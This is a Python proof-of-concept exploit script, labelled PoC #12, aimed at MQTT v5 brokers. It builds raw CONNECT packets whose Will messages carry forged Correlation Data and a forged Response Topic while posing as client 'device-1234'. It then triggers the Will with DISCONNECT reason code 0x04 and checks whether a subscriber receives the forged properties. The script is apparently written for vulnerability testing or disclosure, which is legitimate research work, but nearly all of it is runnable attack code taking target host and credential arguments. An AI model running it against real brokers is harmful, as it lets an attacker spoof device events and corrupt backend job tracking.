#!/usr/bin/env python3
"""
PoC #12 — Will Correlation Data & Response Topic Injection (MQTT v5.0)

Vulnerability:
  An attacker sets Correlation Data and Response Topic in the CONNECT
  Will Properties. When the Will fires (via abnormal disconnect or
  MQTT v5 DISCONNECT with Reason Code 0x04), the broker publishes
  the Will message with these forged properties intact. Backend
  systems matching on Correlation Data may incorrectly associate
  the Will event with a legitimate in-flight job/transaction.

Tests:
  1. Connect with Will containing forged Correlation Data + Response Topic
  2. Trigger Will via MQTT v5 DISCONNECT Reason Code 0x04
  3. Verify subscriber receives Will with forged properties

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
"""

import argparse
import json
import socket
import ssl
import struct
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
WILL_TOPIC = "devices/device-1234/will"
WILL_PAYLOAD = json.dumps({"status": "offline", "reason": "controller_fault"})
CORRELATION_DATA = "job-4711"
RESPONSE_TOPIC = "orchestrator/device-events"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=15)


def enc_utf8(s):
    b = s.encode('utf-8') if isinstance(s, str) else s
    return struct.pack('!H', len(b)) + b


def encode_vbi(val):
    buf = bytearray()
    while True:
        byte = val % 128
        val //= 128
        if val > 0:
            byte |= 0x80
        buf.append(byte)
        if val == 0:
            break
    return bytes(buf)


def encode_remaining_length(length):
    return encode_vbi(length)


def build_v5_connect_with_will(client_id, will_topic, will_payload,
                                will_cd, will_rt, will_qos=0,
                                will_retain=0, keep_alive=5,
                                username=None, password=None):
    proto_name = b'\x00\x04MQTT'
    proto_level = b'\x05'

    flags = 0x02 | 0x04  # Clean Start + Will Flag
    flags |= (will_qos & 0x03) << 3
    if will_retain:
        flags |= 0x20
    if username:
        flags |= 0x80
    if password:
        flags |= 0x40

    var_header = proto_name + proto_level + struct.pack('!B', flags) + struct.pack('!H', keep_alive)
    var_header += b'\x00'  # empty CONNECT properties

    # Will Properties
    will_props_buf = b''
    will_props_buf += b'\x18' + struct.pack('!I', 0)  # Will Delay Interval = 0

    cd_bytes = will_cd.encode('utf-8') if isinstance(will_cd, str) else will_cd
    will_props_buf += b'\x09' + struct.pack('!H', len(cd_bytes)) + cd_bytes

    rt_bytes = will_rt.encode('utf-8')
    will_props_buf += b'\x08' + struct.pack('!H', len(rt_bytes)) + rt_bytes

    will_props_buf += b'\x01\x01'  # PFI = 1 (UTF-8)

    payload = enc_utf8(client_id)
    payload += encode_vbi(len(will_props_buf)) + will_props_buf
    payload += enc_utf8(will_topic)
    wp = will_payload.encode('utf-8') if isinstance(will_payload, str) else will_payload
    payload += struct.pack('!H', len(wp)) + wp
    if username:
        payload += enc_utf8(username)
    if password:
        payload += enc_utf8(password)

    remaining = var_header + payload
    return b'\x10' + encode_remaining_length(len(remaining)) + remaining


def build_v5_disconnect_0x04():
    """DISCONNECT with Reason Code 0x04 (Disconnect with Will Message)."""
    reason_code = 0x04
    props_len = 0
    remaining = struct.pack('B', reason_code) + encode_vbi(props_len)
    return b'\xe0' + encode_remaining_length(len(remaining)) + remaining


def clean_retained(args, topic):
    c = make_client(args, "cleaner-will-cd")
    if connect_wait(c, args.host, args.port):
        c.publish(topic, b'', qos=1, retain=True)
        time.sleep(1)
    c.loop_stop(); c.disconnect()


def main():
    parser = argparse.ArgumentParser(
        description="PoC #12 — Will Correlation Data Injection")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #12 — Will Correlation Data & Response Topic Injection")
    log(f"Target: {args.host}:{args.port}")

    # Step 1: Subscribe to Will topic
    banner("Step 1: Subscribe to Will topic")
    received = []
    received_props = {}
    evt = threading.Event()

    def on_message(client, userdata, msg):
        if not msg.payload:
            return
        received.append({
            "topic": msg.topic,
            "payload": msg.payload.decode(),
        })
        if msg.properties:
            if hasattr(msg.properties, 'CorrelationData') and msg.properties.CorrelationData:
                received_props["correlation_data"] = msg.properties.CorrelationData
            if hasattr(msg.properties, 'ResponseTopic') and msg.properties.ResponseTopic:
                received_props["response_topic"] = msg.properties.ResponseTopic
        evt.set()

    sub = make_client(args, "monitor-backend")
    sub.on_message = on_message
    if not connect_wait(sub, args.host, args.port):
        log("[ERROR] Subscriber could not connect"); return 1
    sub.subscribe(WILL_TOPIC, qos=1)
    time.sleep(1)
    log(f"Subscribed to '{WILL_TOPIC}'")

    # Step 2: Raw CONNECT with forged Will Properties
    banner("Step 2: Attacker CONNECT with forged Will Correlation Data")
    log(f"ClientID:         device-1234")
    log(f"Will Topic:       {WILL_TOPIC}")
    log(f"Correlation Data: {CORRELATION_DATA}")
    log(f"Response Topic:   {RESPONSE_TOPIC}")

    pkt = build_v5_connect_with_will(
        client_id="device-1234",
        will_topic=WILL_TOPIC,
        will_payload=WILL_PAYLOAD,
        will_cd=CORRELATION_DATA,
        will_rt=RESPONSE_TOPIC,
        will_qos=0,
        will_retain=0,
        keep_alive=30,
        username=args.username,
        password=args.password,
    )

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)

    if args.tls:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        if args.ca_cert:
            ctx.load_verify_locations(args.ca_cert)
        else:
            ctx.load_default_certs()
        if args.client_cert and args.client_key:
            ctx.load_cert_chain(args.client_cert, args.client_key)
        sock = ctx.wrap_socket(sock, server_hostname=args.host)

    sock.connect((args.host, args.port))
    sock.sendall(pkt)

    try:
        connack = sock.recv(1024)
        if len(connack) >= 4:
            rc = connack[3]
            log(f"CONNACK received (reason={rc})")
            if rc == 0:
                log("CONNECT accepted — Will with forged properties registered")
            else:
                log(f"CONNECT rejected (reason={rc})")
                sock.close()
                sub.loop_stop(); sub.disconnect()
                return 1
        else:
            log("Short/no CONNACK")
            sock.close()
            sub.loop_stop(); sub.disconnect()
            return 1
    except socket.timeout:
        log("No CONNACK received (timeout)")
        sock.close()
        sub.loop_stop(); sub.disconnect()
        return 1

    # Step 3: Trigger Will via DISCONNECT 0x04
    banner("Step 3: Trigger Will via DISCONNECT Reason Code 0x04")
    disconnect_pkt = build_v5_disconnect_0x04()
    sock.sendall(disconnect_pkt)
    time.sleep(0.5)
    sock.close()
    log("Sent DISCONNECT with Reason Code 0x04 (Disconnect with Will Message)")

    # Step 4: Wait for Will delivery
    banner("Step 4: Wait for Will message delivery")
    got = evt.wait(timeout=15)

    sub.loop_stop(); sub.disconnect()

    # Results
    banner("SUMMARY")
    if got and received:
        msg = received[0]
        log(f"Will received on topic: {msg['topic']}")
        log(f"Will payload:           {msg['payload']}")

        cd = received_props.get("correlation_data")
        rt = received_props.get("response_topic")

        if cd:
            cd_str = cd.decode('utf-8') if isinstance(cd, bytes) else str(cd)
            log(f"Correlation Data:       {cd_str}")
        else:
            log("Correlation Data:       (not present)")

        if rt:
            log(f"Response Topic:         {rt}")
        else:
            log("Response Topic:         (not present)")

        log("")
        if cd and rt:
            cd_check = cd.decode('utf-8') if isinstance(cd, bytes) else str(cd)
            if cd_check == CORRELATION_DATA and rt == RESPONSE_TOPIC:
                log("[VULNERABILITY CONFIRMED]")
                log("")
                log("Will published with attacker's forged Correlation Data and Response Topic.")
                log("Backend systems matching Correlation Data 'job-4711' will incorrectly")
                log("associate this Will event with a legitimate in-flight job/transaction.")
                log("")
                log("Attack chain:")
                log("  1. Attacker CONNECTs with Will containing forged CD + RT")
                log("  2. Attacker sends DISCONNECT 0x04 (triggers Will)")
                log("  3. Broker publishes Will with forged properties intact")
                log("  4. Backend matches CD='job-4711' → misattributes event")
                return 0
            else:
                log("[PARTIAL] Will received but property values don't match")
                return 1
        else:
            log("[PARTIAL] Will received but missing Correlation Data or Response Topic")
            return 1
    else:
        log("[FAIL] No Will message received within timeout")
        return 1


if __name__ == "__main__":
    sys.exit(main())
